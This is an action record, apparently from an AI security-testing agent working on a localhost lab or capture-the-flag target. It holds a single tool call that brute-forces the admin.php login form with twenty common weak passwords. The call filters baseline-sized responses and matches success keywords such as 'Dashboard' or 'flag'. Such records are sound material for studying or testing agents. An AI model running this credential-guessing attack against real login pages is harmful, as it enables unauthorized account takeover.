# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 使用brute工具对admin.php进行HTTP表单弱口令爆破

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, 批量测试更多弱口令与注入变体，排除702字节基线响应识别成功登录","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32843","body":"username=admin\u0026password=admin\nusername=admin\u0026password=password\nusername=admin\u0026password=123456\nusername=admin\u0026password=admin123\nusername=admin\u0026password=root\nusername=admin\u0026password=toor\nusername=admin\u0026password=pass\nusername=admin\u0026password=test\nusername=admin\u0026password=guest\nusername=admin\u0026password=master\nusername=admin\u0026password=qwerty\nusername=admin\u0026password=abc123\nusername=admin\u0026password=letmein\nusername=admin\u0026password=welcome\nusername=admin\u0026password=monkey\nusername=admin\u0026password=dragon\nusername=admin\u0026password=login\nusername=admin\u0026password=princess\nusername=admin\u0026password=football\nusername=admin\u0026password=shadow","concurrent":5,"content-type":"application/x-www-form-urlencoded","exclude-size":"702","method":"POST","paths":"/admin.php\n/admin.php\n/admin.php\n/admin.php\n/admin.php\n/admin.php\n/admin.php\n/admin.php\n/admin.php\n/admin.php\n/admin.php\n/admin.php\n/admin.php\n/admin.php\n/admin.php\n/admin.php\n/admin.php\n/admin.php\n/admin.php\n/admin.php","redirect-times":0,"regexp-match":"(Welcome|Dashboard|flag|admin panel|success|logout|Welcome admin)","timeout":10},"human_readable_thought":"使用brute工具对admin.php进行HTTP表单弱口令爆破","identifier":"brute_admin_http_login"}
```

